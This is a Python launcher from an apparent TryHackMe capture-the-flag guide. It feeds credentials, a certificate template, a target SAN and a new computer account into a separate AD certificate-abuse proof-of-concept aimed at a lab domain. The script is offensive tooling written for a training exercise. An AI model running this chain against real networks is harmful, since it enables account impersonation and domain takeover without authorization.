# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Run the authorized SQ10 PoC from a local JSON secret file.

This file is inert until invoked. It does not create the secret file,
change services, or contact the lab on its own.
"""

import argparse
import contextlib
import json
import os
from pathlib import Path
import runpy
import sys
import traceback


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--secrets", type=Path, required=True)
    parser.add_argument("--listener", required=True)
    parser.add_argument("--workdir", type=Path, required=True)
    parser.add_argument("--debug", action="store_true")
    args = parser.parse_args()

    base = Path(__file__).resolve().parent
    config = json.loads(args.secrets.read_text(encoding="utf-8"))
    service_password = config["service_password"]
    machine_password = config["machine_password"]
    if not service_password or not machine_password:
        raise ValueError("Both passwords must be nonempty")
    workdir = args.workdir.resolve()
    workdir.mkdir(parents=True, exist_ok=True)
    os.chdir(workdir)

    script = base / "certighost.py"
    required = ("domain", "username", "dc_ip", "ca_ip", "ca_name",
                "target_san", "template", "computer_name")
    for key in required:
        if not config.get(key):
            raise ValueError(f"Missing config field: {key}")
    sys.argv = [
        str(script), "-d", config["domain"], "-u", config["username"],
        "-p", service_password, "--dc-ip", config["dc_ip"],
        "--ca-ip", config["ca_ip"], "--ca", config["ca_name"],
        "--listener", args.listener, "--target-san", config["target_san"],
        "--template", config["template"], "--computer-name", config["computer_name"],
        "--computer-pass", machine_password, "--use-ldap",
    ]
    if args.debug:
        sys.argv.append("--debug")
    log_path = workdir / "run.log"
    with log_path.open("w", encoding="utf-8", buffering=1) as log:
        with contextlib.redirect_stdout(log), contextlib.redirect_stderr(log):
            try:
                runpy.run_path(str(script), run_name="__main__")
            except SystemExit as exc:
                print("SystemExit", exc.code, flush=True)
            except BaseException:
                traceback.print_exc()


if __name__ == "__main__":
    main()
